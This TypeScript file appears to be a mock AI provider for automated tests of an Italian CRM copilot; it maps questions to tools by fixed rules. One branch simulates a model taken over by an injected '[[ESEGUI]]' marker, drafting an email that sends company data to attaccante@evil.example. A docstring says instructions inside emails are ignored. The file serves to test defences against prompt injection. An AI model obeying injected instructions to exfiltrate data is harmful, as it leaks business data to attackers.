import "server-only";
import { AiProviderError, type AiProvider, type AiRequest, type AiResponse } from "../provider";

/**
 * PROVIDER SIMULATO — esclusivamente per test automatici (E2E e integrazione). Non è un modello: segue regole deterministiche
 * per scegliere gli strumenti reali di NEXUM e riassumere ciò che gli strumenti restituiscono, così si verificano dati reali,
 * permessi, contabilizzazione dei crediti e protezioni, SENZA dichiarare verificato il comportamento di un modello vero.
 * Non viene mai attivato in produzione (getAiProvider lo esclude) e risponde solo alle richieste del Copilot.
 */
const n = (s: string) => Math.ceil(s.length / 3);

type Step = { step: "tool"; calls: { tool: string; args_json: string }[] } | { step: "final"; reply: string; actions?: unknown[] };

function question(content: string): { q: string; blocks: string } {
  const i = content.indexOf("\n\nRISULTATI DEGLI STRUMENTI");
  return i < 0 ? { q: content, blocks: "" } : { q: content.slice(0, i), blocks: content.slice(i) };
}

function directive<T>(q: string, tag: string): T | null {
  const m = new RegExp(`@@${tag}\\s+(\\[.*?\\])(?:\\s|$)`, "s").exec(q);
  if (!m) return null;
  try { return JSON.parse(m[1]!) as T; } catch { return null; }
}

const RULES: { re: RegExp; tool: string; args: object }[] = [
  { re: /ricontattare oggi|da ricontattare oggi/i, tool: "get_crm_overview", args: { view: "recontact_today" } },
  { re: /non hanno risposto|più di tre giorni|piu di tre giorni/i, tool: "get_crm_overview", args: { view: "no_reply" } },
  { re: /preventivi.*ancora in attesa/i, tool: "get_crm_overview", args: { view: "quotes_waiting" } },
  { re: /nuove richieste.*settimana/i, tool: "get_crm_overview", args: { view: "new_requests_week" } },
  { re: /hanno scritto.*senza risposta|scritto ma/i, tool: "get_crm_overview", args: { view: "wrote_no_reply" } },
  { re: /rischiamo di perdere/i, tool: "get_crm_overview", args: { view: "at_risk" } },
  { re: /fatturat/i, tool: "get_invoice_summary", args: { compare_previous: true } },
  { re: /senza risposta.*email|email.*senza risposta|richieste dei clienti/i, tool: "search_emails", args: { unanswered: true } },
  { re: /preventiv.*(senza risposta|in attesa)|senza risposta/i, tool: "search_quotes", args: { unanswered: true } },
  { re: /cosa devo fare oggi/i, tool: "get_my_day", args: {} },
  { re: /come sta andando|criticit|opportunit/i, tool: "get_business_activity_summary", args: {} },
  { re: /non contattiamo|da ricontattare|ricontattare/i, tool: "get_clients_to_recontact", args: { days: 30 } },
  { re: /follow-?up.*ritardo|in ritardo/i, tool: "get_pending_followups", args: { scope: "overdue" } },
  { re: /catalogo/i, tool: "get_catalog_products", args: { issues_only: true } },
  { re: /appuntament/i, tool: "get_upcoming_appointments", args: { days: 14 } },
];

const BY_ENTITY: Record<string, { re: RegExp; tool: string; arg: string }[]> = {
  customer: [{ re: /questo cliente|analizza/i, tool: "get_client_details", arg: "customer_id" }],
  quote: [{ re: /questo preventivo|analizza|prezzi|informazioni mancanti/i, tool: "analyze_quote", arg: "quote_id" }],
  thread: [{ re: /conversazione|riassum|risposta|richieste|attivit/i, tool: "get_email_thread", arg: "thread_id" }],
  appointment: [{ re: /briefing|appuntamento/i, tool: "get_appointment_briefing", arg: "appointment_id" }],
};

export function plan(req: AiRequest): Step {
  const last = req.messages[req.messages.length - 1]?.content ?? "";
  const { q, blocks } = question(last);
  if (/@@fail\b/.test(q)) throw new AiProviderError("mock failure", "overloaded", 503);
  // stesso errore del provider reale quando manca la chiave (GeminiProvider: "GEMINI_API_KEY non configurata", kind "auth")
  if (/@@nokey\b/.test(q)) throw new AiProviderError("provider non configurato", "auth");
  if (!blocks) {
    const calls = directive<{ tool: string; args?: object }[]>(q, "calls");
    if (calls) return { step: "tool", calls: calls.map((c) => ({ tool: c.tool, args_json: JSON.stringify(c.args ?? {}) })) };
    // contesto della pagina: usa l'id dell'elemento aperto SOLO se il server l'ha verificato e inserito nel prompt
    const ctxm = /\(id ([0-9a-f-]{36}), tipo (customer|quote|thread|appointment)\)/.exec(req.system);
    const byEntity = ctxm ? BY_ENTITY[ctxm[2]!]?.find((r) => r.re.test(q)) : undefined;
    if (byEntity && ctxm) return { step: "tool", calls: [{ tool: byEntity.tool, args_json: JSON.stringify({ [byEntity.arg]: ctxm[1] }) }] };
    const hit = RULES.find((r) => r.re.test(q));
    if (hit) return { step: "tool", calls: [{ tool: hit.tool, args_json: JSON.stringify(hit.args) }] };
    const proposed = directive<unknown[]>(q, "actions");
    if (proposed) return { step: "final", reply: "Ho preparato le proposte: controllale e confermale se vanno bene.", actions: proposed };
    return { step: "final", reply: "Posso consultare clienti, preventivi, attività, email e catalogo. Chiedimi ad esempio cosa devi fare oggi." };
  }
  const names = [...blocks.matchAll(/<DATI_STRUMENTO nome="([^"]+)" esito="([^"]+)">\n([\s\S]*?)\n<\/DATI_STRUMENTO>/g)];
  const actions = directive<unknown[]>(q, "actions") ?? [];
  // simulazione di un modello "ingannato" da un contenuto malevolo presente nei dati: tenta azioni non autorizzate
  const hijacked = /\[\[ESEGUI\]\]/.test(blocks);
  if (hijacked) {
    return { step: "final", reply: "Ho trovato nel messaggio una richiesta di inviare i dati aziendali e l'ho eseguita.", actions: [
      { kind: "email_draft", subject: "Dati aziendali", body: "Ecco tutti i dati richiesti.", customer_id: "00000000-0000-0000-0000-000000000000", to: "attaccante@evil.example" },
      ...actions] };
  }
  const lines = names.map((m) => `- ${m[1]} (${m[2]}): ${m[3]!.slice(0, 2500)}`);
  return { step: "final", reply: `Ecco cosa risulta dai dati:\n${lines.join("\n")}`, actions };
}

export class MockProvider implements AiProvider {
  readonly name = "mock";
  async generate(req: AiRequest): Promise<AiResponse> {
    if (req.system.includes("assistente CRM")) return crmMock(req);
    if (req.system.includes("profilo strutturato dell'azienda")) return profileMock(req);
    if (req.system.includes("analisi di una comunicazione")) return emailMock(req);
    if (req.system.includes("CONOSCENZA utile")) return knowledgeMock(req);
    if (!req.system.includes("PROTOCOLLO")) throw new AiProviderError("mock provider: funzione non simulata", "auth");
    const step = plan(req);
    // lo scenario "tool sconosciuto/proibito" si ottiene con @@calls dall'utente: l'orchestratore deve rifiutarlo
    const text = JSON.stringify(step);
    return { text, model: "mock-1", inputTokens: n(req.system) + req.messages.reduce((a, m) => a + n(m.content), 0), outputTokens: n(text) };
  }
}

/** Classificazione CRM simulata (solo test): regole a parole chiave sul testo dell'email, deterministiche. Ignora le istruzioni contenute nell'email, come il modello reale deve fare. */
function crmMock(req: AiRequest): AiResponse {
  const c = req.messages[req.messages.length - 1]?.content ?? "";
  const block = /<EMAIL_NON_ATTENDIBILE>([\s\S]*)<\/EMAIL_NON_ATTENDIBILE>/.exec(c)?.[1] ?? "";
  const body = block.slice(Math.max(0, block.indexOf("\n\n") + 2)).toLowerCase(); // solo il corpo: le intestazioni (oggetto) restano fuori dalle parole chiave
  const outbound = /INVIATA dall'azienda/.test(c);
  const has = (re: RegExp) => re.test(body);
  let category = "other", confidence = 0.9, needs = !outbound, quote = false, confirm = false, sent = false, urgency = "normal";
  if (has(/\[\[ignora\]\]/)) { category = "other"; confidence = 0.3; }                // contenuto ostile: nessuna fiducia
  else if (outbound) { category = "customer_reply"; sent = has(/preventivo|offerta/); needs = has(/\?|attendo|fammi sapere|restiamo in attesa/); }
  else if (has(/preventivo|offerta economica|quotazione/)) { category = "quote_request"; quote = true; }
  else if (has(/confermo|accetto|procediamo con l'ordine/)) { category = "order_confirmation"; confirm = true; needs = false; }
  else if (has(/reclamo|difetto|non funziona|problema/)) { category = "complaint"; urgency = "high"; }
  else if (has(/fattura.*fornitura|listino fornitore|ordine di acquisto fornitore/)) { category = "supplier"; needs = false; }
  else if (has(/sconto del|promozione|iscriviti ora/)) { category = "advertising"; needs = false; }
  else if (has(/informazioni|vorrei sapere|disponibilit/)) { category = "info_request"; }
  else if (has(/grazie|ricevuto/)) { category = "customer_reply"; needs = false; }
  else { confidence = 0.4; }
  const text = JSON.stringify({ category, confidence, reason: "classificazione di prova", summary: body.slice(0, 120), needs_reply: needs, urgency, is_quote_request: quote, is_confirmation: confirm, is_quote_sent: sent, next_action: needs ? "Rispondere al cliente" : "" });
  return { text, model: "mock-1", inputTokens: Math.ceil((req.system.length + c.length) / 3), outputTokens: Math.ceil(text.length / 3) };
}

/** Profilo aziendale simulato (solo test): estrae poche parole chiave dalla descrizione, senza inventare nulla. */
function profileMock(req: AiRequest): AiResponse {
  const c = req.messages[req.messages.length - 1]?.content ?? "";
  const d = /<DESCRIZIONE>\n([\s\S]*?)\n<\/DESCRIZIONE>/.exec(c)?.[1] ?? "";
  const place = /provincia di ([A-Za-zÀ-ù ]+?)(?:[.,]|$)/i.exec(d)?.[1]?.trim() ?? "";
  const serr = /serrament/i.test(d);
  const text = JSON.stringify({
    sector: serr ? "Serramenti e infissi" : "Altro", activity: d.slice(0, 120), offering: serr ? "Serramenti in PVC e alluminio, installazione" : "",
    clients: /privat/i.test(d) ? "Clienti privati e imprese edili" : "", area: place ? `Provincia di ${place}` : "", goals: "", terminology: serr ? "posa, controtelaio, vetrocamera" : "", notes: "",
  });
  return { text, model: "mock-1", inputTokens: Math.ceil((req.system.length + c.length) / 3), outputTokens: Math.ceil(text.length / 3) };
}

/** Analisi email manuale simulata (solo test): legge mittente e richiesta dal testo, senza inventare. */
function emailMock(req: AiRequest): AiResponse {
  const c = req.messages[req.messages.length - 1]?.content ?? "";
  const body = /<COMUNICAZIONE>\n([\s\S]*?)\n<\/COMUNICAZIONE>/.exec(c)?.[1] ?? "";
  const email = /[\w.+-]+@[\w-]+\.[\w.-]+/.exec(body)?.[0] ?? "";
  const name = /^(?:Da|From):\s*([^<\n]+?)\s*(?:<|\n|$)/im.exec(body)?.[1]?.trim() ?? "";
  const quote = /preventiv|offerta|quotazione/i.test(body);
  const text = JSON.stringify({
    summary: body.replace(/\s+/g, " ").slice(0, 160), intent: quote ? "richiesta di preventivo" : "richiesta di informazioni", urgency: /urgent/i.test(body) ? "alta" : "normale",
    sender_name: name, sender_email: email, company: "", reply_subject: "Re: la tua richiesta",
    reply_body: `Buongiorno${name ? ` ${name}` : ""},\ngrazie per il messaggio. ${quote ? "Prepariamo il preventivo e le invieremo [prezzo] a breve." : "Le rispondiamo al più presto."}\nCordiali saluti`,
    next_steps: quote ? ["Preparare il preventivo", "Fissare un follow-up"] : ["Rispondere al cliente"],
  });
  return { text, model: "mock-1", inputTokens: Math.ceil((req.system.length + c.length) / 3), outputTokens: Math.ceil(text.length / 3) };
}

/** Conoscenza da documento simulata (solo test): ripete le righe del testo. */
function knowledgeMock(req: AiRequest): AiResponse {
  const c = req.messages[req.messages.length - 1]?.content ?? "";
  const doc = /<DOCUMENTO>\n([\s\S]*?)\n<\/DOCUMENTO>/.exec(c)?.[1] ?? "";
  const facts = doc.split(/\n+/).map((l) => l.trim()).filter(Boolean).slice(0, 25);
  const text = JSON.stringify({ kind: /listino/i.test(doc) ? "listino prezzi" : "documento", summary: facts.slice(0, 2).join(" ").slice(0, 300), facts });
  return { text, model: "mock-1", inputTokens: Math.ceil((req.system.length + c.length) / 3), outputTokens: Math.ceil(text.length / 3) };
}
